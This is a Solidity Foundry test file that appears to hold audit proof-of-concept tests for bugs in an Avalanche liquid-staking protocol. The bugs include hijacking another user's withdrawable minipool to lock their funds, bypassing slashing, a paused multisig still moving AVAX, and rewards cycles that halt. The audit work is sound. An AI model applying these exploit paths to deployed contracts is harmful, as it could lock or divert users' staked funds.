// SPDX-License-Identifier: GPL-3.0-only
pragma solidity 0.8.17;

import "../unit/utils/BaseTest.sol";
import {FixedPointMathLib} from "@rari-capital/solmate/src/utils/FixedPointMathLib.sol";

/// Reviewer C (state over time) proofs. Every test PASSES while the bug exists.
contract ReviewCTest is BaseTest {
	using FixedPointMathLib for uint256;

	uint256 private constant TOTAL_INITIAL_SUPPLY = 22500000 ether;

	function setUp() public override {
		super.setUp();
		vm.startPrank(guardian);
		ggp.approve(address(vault), TOTAL_INITIAL_SUPPLY.mulWadDown(.20 ether));
		vault.depositToken("RewardsPool", ggp, TOTAL_INITIAL_SUPPLY.mulWadDown(.20 ether));
		vm.stopPrank();
	}

	function _nodeOp(string memory name, uint128 ggpStake) internal returns (address op) {
		op = getActorWithTokens(name, 10_000 ether, ggpStake);
		vm.startPrank(op);
		ggp.approve(address(staking), ggpStake);
		staking.stakeGGP(ggpStake);
		vm.stopPrank();
	}

	function _create(address op, address nodeID, uint256 duration) internal {
		vm.prank(op);
		minipoolMgr.createMinipool{value: 1000 ether}(nodeID, duration, 0.02 ether, 1000 ether);
	}

	function _fundLiquidity(uint256 amt) internal {
		rialto.depositggAVAX(amt);
	}

	// ------------------------------------------------------------------
	// C-01 createMinipool lets anyone overwrite a Withdrawable/Error minipool of another owner
	// ------------------------------------------------------------------
	function test_C01_hijackWithdrawableMinipool() public {
		address alice = _nodeOp("alice", 200 ether);
		address bob = _nodeOp("bob", 200 ether);
		address nodeID = address(0xA11CE);

		_create(alice, nodeID, 14 days);
		_fundLiquidity(2000 ether);
		rialto.processMinipoolStart(nodeID);
		skip(14 days);
		rialto.processMinipoolEndWithRewards(nodeID);

		MinipoolManager.Minipool memory mp = minipoolMgr.getMinipoolByNodeID(nodeID);
		assertEq(mp.status, uint256(MinipoolStatus.Withdrawable));
		uint256 aliceOwed = mp.avaxNodeOpAmt + mp.avaxNodeOpRewardAmt;
		assertGt(aliceOwed, 1000 ether);

		// Bob, an unrelated user, reuses Alice's nodeID before she withdraws
		_create(bob, nodeID, 14 days);
		mp = minipoolMgr.getMinipoolByNodeID(nodeID);
		assertEq(mp.owner, bob);
		assertEq(mp.avaxNodeOpRewardAmt, 0);

		// Alice can no longer withdraw what she is owed
		uint256 aliceBal = alice.balance;
		vm.prank(alice);
		vm.expectRevert(MinipoolManager.OnlyOwner.selector);
		minipoolMgr.withdrawMinipoolFunds(nodeID);

		// Bob exits with his own deposit back (costless attack)
		skip(5 days);
		uint256 bobBal = bob.balance;
		vm.prank(bob);
		minipoolMgr.cancelMinipool(nodeID);
		assertEq(bob.balance, bobBal + 1000 ether);

		// Alice's AVAX + rewards remain locked in the vault with no path out
		assertEq(alice.balance, aliceBal);
		assertGe(vault.balanceOf("MinipoolManager"), aliceOwed);
		assertEq(staking.getAVAXStake(alice), 1000 ether); // stale stake bookkeeping
	}

	// ------------------------------------------------------------------
	// C-02 recordStakingEnd reverts when slash > staked GGP (price move / long duration)
	// ------------------------------------------------------------------
	function test_C02_slashExceedsStakeBlocksStakingEnd() public {
		address alice = _nodeOp("alice", 100 ether); // exactly MinCollateralizationRatio (10%)
		address nodeID = address(0xB0B);
		_create(alice, nodeID, 365 days);
		_fundLiquidity(2000 ether);
		rialto.processMinipoolStart(nodeID);

		skip(365 days);
		// GGP drops 5% against AVAX during the validation period
		rialto.setGGPPriceInAVAX(0.95 ether, block.timestamp);

		MinipoolManager.Minipool memory mp = minipoolMgr.getMinipoolByNodeID(nodeID);
		uint256 slash = minipoolMgr.calculateGGPSlashAmt(minipoolMgr.getExpectedAVAXRewardsAmt(mp.duration, mp.avaxLiquidStakerAmt));
		assertGt(slash, staking.getGGPStake(alice));

		vm.expectRevert(); // arithmetic underflow in Staking.decreaseGGPStake
		rialto.processMinipoolEndWithoutRewards(nodeID);

		// The only way out for the multisig is recordStakingError, which skips slashing entirely
		vm.prank(address(rialto));
		minipoolMgr.recordStakingError{value: 2000 ether}(nodeID, "x");
		assertEq(staking.getGGPStake(alice), 100 ether); // node operator kept every GGP
	}

	// ------------------------------------------------------------------
	// C-03 disabled multisig (and pauseEverything) does not stop assigned multisig from moving funds
	// ------------------------------------------------------------------
	function test_C03_disabledMultisigStillControlsMinipool() public {
		address alice = _nodeOp("alice", 200 ether);
		address nodeID = address(0xC0C);
		_create(alice, nodeID, 14 days);
		_fundLiquidity(2000 ether);

		// Defender pauses everything; this disables every multisig
		vm.prank(guardian);
		ocyticus.pauseEverything();
		(, bool enabled) = multisigMgr.getMultisig(0);
		assertFalse(enabled);

		uint256 before = address(rialto).balance;
		vm.startPrank(address(rialto));
		minipoolMgr.claimAndInitiateStaking(nodeID); // still succeeds
		vm.stopPrank();
		assertEq(address(rialto).balance, before + 2000 ether);
		assertEq(ggAVAX.stakingTotalAssets(), 1000 ether);
	}

	// ------------------------------------------------------------------
	// C-04 cancel moratorium is keyed to the staker's rewardsStartTime, not the minipool
	// ------------------------------------------------------------------
	function test_C04_cancelMoratoriumBypass() public {
		store.setUint(keccak256("ProtocolDAO.MinipoolCancelMoratoriumSeconds"), 5 days);
		address alice = _nodeOp("alice", 500 ether);
		_create(alice, address(0xD1), 14 days);
		skip(6 days);
		// Brand new minipool, cancelled in the same block it was created
		_create(alice, address(0xD2), 14 days);
		vm.prank(alice);
		minipoolMgr.cancelMinipool(address(0xD2));
		assertEq(minipoolMgr.getMinipoolByNodeID(address(0xD2)).status, uint256(MinipoolStatus.Canceled));
	}

	// ------------------------------------------------------------------
	// C-05 recordStakingError never decreases minipoolCount
	// ------------------------------------------------------------------
	function test_C05_errorPathLeaksMinipoolCount() public {
		address alice = _nodeOp("alice", 200 ether);
		address nodeID = address(0xE1);
		_create(alice, nodeID, 14 days);
		_fundLiquidity(2000 ether);
		rialto.processMinipoolStart(nodeID);

		vm.prank(address(rialto));
		minipoolMgr.recordStakingError{value: 2000 ether}(nodeID, "err");
		vm.prank(alice);
		minipoolMgr.withdrawMinipoolFunds(nodeID);

		assertEq(minipoolMgr.getMinipoolByNodeID(nodeID).status, uint256(MinipoolStatus.Finished));
		assertEq(staking.getAVAXAssigned(alice), 0);
		assertEq(staking.getAVAXStake(alice), 0);
		assertEq(staking.getMinipoolCount(alice), 1); // no active minipool, count stays 1 forever

		// Rewards distribution will therefore never reset rewardsStartTime: alice stays "eligible"
		skip(29 days);
		rialto.processGGPRewards();
		assertGt(staking.getRewardsStartTime(alice), 0);
		assertTrue(nopClaim.isEligible(alice));
	}

	// ------------------------------------------------------------------
	// C-06 slash uses the full requested duration for a single 14-day cycle
	// ------------------------------------------------------------------
	function test_C06_slashChargesFullDurationPerCycle() public {
		address alice = _nodeOp("alice", 1000 ether);
		address nodeID = address(0xF1);
		_create(alice, nodeID, 365 days);
		_fundLiquidity(2000 ether);
		rialto.processMinipoolStart(nodeID);
		skip(14 days); // one validation cycle
		rialto.processMinipoolEndWithoutRewards(nodeID);

		MinipoolManager.Minipool memory mp = minipoolMgr.getMinipoolByNodeID(nodeID);
		uint256 cycleExpected = minipoolMgr.calculateGGPSlashAmt(minipoolMgr.getExpectedAVAXRewardsAmt(mp.endTime - mp.startTime, 1000 ether));
		assertEq(mp.ggpSlashAmt, 100 ether); // a full year of expected rewards
		assertGt(mp.ggpSlashAmt, cycleExpected * 20); // ~26x what the failed cycle could have earned
	}

	// ------------------------------------------------------------------
	// C-07 AVAX assigned high-water is double counted after recreateMinipool
	// ------------------------------------------------------------------
	function test_C07_highWaterDoubleCountOnRecreate() public {
		address alice = _nodeOp("alice", 3000 ether);
		address nodeID = address(0x1234);
		_create(alice, nodeID, 14 days);
		_fundLiquidity(10_000 ether);
		rialto.processMinipoolStart(nodeID);
		skip(14 days);
		rialto.processMinipoolEndWithRewards(nodeID);

		vm.prank(address(rialto));
		minipoolMgr.recreateMinipool(nodeID);
		uint256 assignedNow = staking.getAVAXAssigned(alice);
		rialto.processMinipoolStart(nodeID);

		uint256 hw = staking.getAVAXAssignedHighWater(alice);
		// The most AVAX ever assigned at once is assignedNow (~1004), but HW is ~2004
		assertEq(hw, 1000 ether + assignedNow);
		assertGt(hw, assignedNow + 900 ether);
		// Effective GGP for rewards: capped by 150% of HW; doubles vs the correct HW
		uint256 eff = staking.getEffectiveGGPStaked(alice);
		uint256 correct = assignedNow.mulWadDown(1.5 ether);
		assertApproxEqAbs(eff, 3000 ether, 1e12);
		assertGt(eff, correct + 1000 ether);
	}

	// ------------------------------------------------------------------
	// C-08 inflate() discards the partial interval on every cycle
	// ------------------------------------------------------------------
	function test_C08_inflationRemainderLost() public {
		uint256 start = rewardsPool.getInflationIntervalStartTime();
		uint256 supply0 = dao.getTotalGGPCirculatingSupply();
		skip(28 days + 23 hours);
		rewardsPool.startRewardsCycle();
		assertEq(rewardsPool.getInflationIntervalStartTime(), block.timestamp); // 23h dropped
		skip(28 days + 23 hours);
		rewardsPool.startRewardsCycle();
		uint256 elapsedIntervals = (block.timestamp - start) / 1 days; // 57
		assertEq(elapsedIntervals, 57);
		uint256 expected = supply0;
		for (uint256 i = 0; i < elapsedIntervals; i++) expected = expected.mulWadDown(dao.getInflationIntervalRate());
		uint256 actual = dao.getTotalGGPCirculatingSupply();
		assertLt(actual, expected); // only 56 intervals minted
		uint256 fiftySix = supply0;
		for (uint256 i = 0; i < 56; i++) fiftySix = fiftySix.mulWadDown(dao.getInflationIntervalRate());
		assertEq(actual, fiftySix);
	}

	// ------------------------------------------------------------------
	// C-09 reaching the GGP cap bricks startRewardsCycle permanently
	// ------------------------------------------------------------------
	function test_C09_inflationCapHaltsRewardsForever() public {
		uint256 cycles;
		bool reverted;
		for (uint256 i = 0; i < 80; i++) {
			skip(28 days);
			try rewardsPool.startRewardsCycle() {
				cycles++;
			} catch {
				reverted = true;
				break;
			}
		}
		assertTrue(reverted);
		uint256 circ = dao.getTotalGGPCirculatingSupply();
		assertLt(circ, ggp.totalSupply()); // tokens left that can never be released
		uint256 count = rewardsPool.getRewardsCycleCount();
		// once stuck, it never recovers
		skip(365 days);
		vm.expectRevert(RewardsPool.MaximumTokensReached.selector);
		rewardsPool.startRewardsCycle();
		assertEq(rewardsPool.getRewardsCycleCount(), count);
		assertGt(vault.balanceOfToken("RewardsPool", ggp), 0);
		emit log_named_uint("cycles before halt", cycles);
		emit log_named_uint("unreleased GGP", ggp.totalSupply() - circ);
	}

	// ------------------------------------------------------------------
	// C-10 MinipoolManager.receiveWithdrawalAVAX has no caller check (sibling ggAVAX.receive checks WAVAX)
	// ------------------------------------------------------------------
	function test_C10_receiveWithdrawalAVAXOpenToAnyone() public {
		address outsider = getActor("outsider");
		vm.deal(outsider, 1 ether);
		uint256 mmBal = address(minipoolMgr).balance;
		uint256 vaultLedger = vault.balanceOf("MinipoolManager");
		vm.prank(outsider);
		minipoolMgr.receiveWithdrawalAVAX{value: 1 ether}();
		assertEq(address(minipoolMgr).balance, mmBal + 1 ether); // accepted from a non-Vault caller
		assertEq(vault.balanceOf("MinipoolManager"), vaultLedger); // never accounted, no way out
	}

	// ------------------------------------------------------------------
	// seen-low: startRewardsCycle divides by zero when no multisig is enabled
	// ------------------------------------------------------------------
	function test_seen_noEnabledMultisigBricksRewardsCycle() public {
		vm.prank(guardian);
		multisigMgr.disableMultisig(address(rialto));
		skip(29 days);
		vm.expectRevert(); // division by zero
		rewardsPool.startRewardsCycle();
	}
}
